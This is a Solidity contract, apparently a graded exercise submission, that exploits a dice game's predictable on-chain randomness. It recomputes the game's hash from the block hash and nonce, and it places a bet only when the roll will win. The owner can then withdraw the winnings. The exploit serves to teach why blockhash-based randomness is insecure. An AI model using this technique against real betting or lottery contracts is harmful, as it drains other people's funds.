pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);

    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public diceGame;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    function riggedRoll() external {
        uint256 required = 0.002 ether;
        uint256 available = address(this).balance;
        if (available < required) revert NotEnoughETH(required, available);

        // Same inputs as DiceGame; both calls run in one transaction, so the block and nonce match
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;
        if (roll > 5) revert NotWinningRoll(roll);

        diceGame.rollTheDice{ value: required }();
    }

    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 available = address(this).balance;
        if (_amount > available) revert InsufficientBalance(_amount, available);

        (bool success, ) = _addr.call{ value: _amount }("");
        require(success, "Withdraw failed");
    }

    receive() external payable {}
}
